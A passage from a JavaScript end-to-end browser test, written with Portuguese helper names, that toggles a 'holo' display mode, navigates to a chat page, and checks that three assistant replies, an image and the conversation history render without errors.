  assert.equal(await js(nav, 'document.body.classList.contains("holo") && document.getElementById("btn-holo").getAttribute("aria-pressed")'), 'true');
  await clicar(nav, 'btn-holo');
  await esperar(nav, '!document.body.classList.contains("holo")');
  assert.match(await estado(), /\S/);

  // 5) o Chat: a mesma conversa (as três falas e as respostas, com a imagem)
  await js(nav, 'window.__paginaAntiga = true; document.getElementById("btn-chat").click()');
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete" && location.pathname === "/chat"');
  await esperar(nav, 'document.querySelectorAll(".msg-agente .conteudo").length === 3');
  assert.deepEqual(await respostas(nav), ['Oi! Tudo certo por aqui.', 'Parte um.\n\nParte dois.', 'Pronto: o farol está aí.']);
  await esperar(nav, 'document.querySelectorAll(".msg-agente figure.midia-imagem").length === 1');
  // e de volta para a esfera, que mostra a conversa
  await ir(nav, `${base}/voz`);
  await esperar(nav, 'document.getElementById("historico-lista").textContent.includes("o farol está aí")');
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});
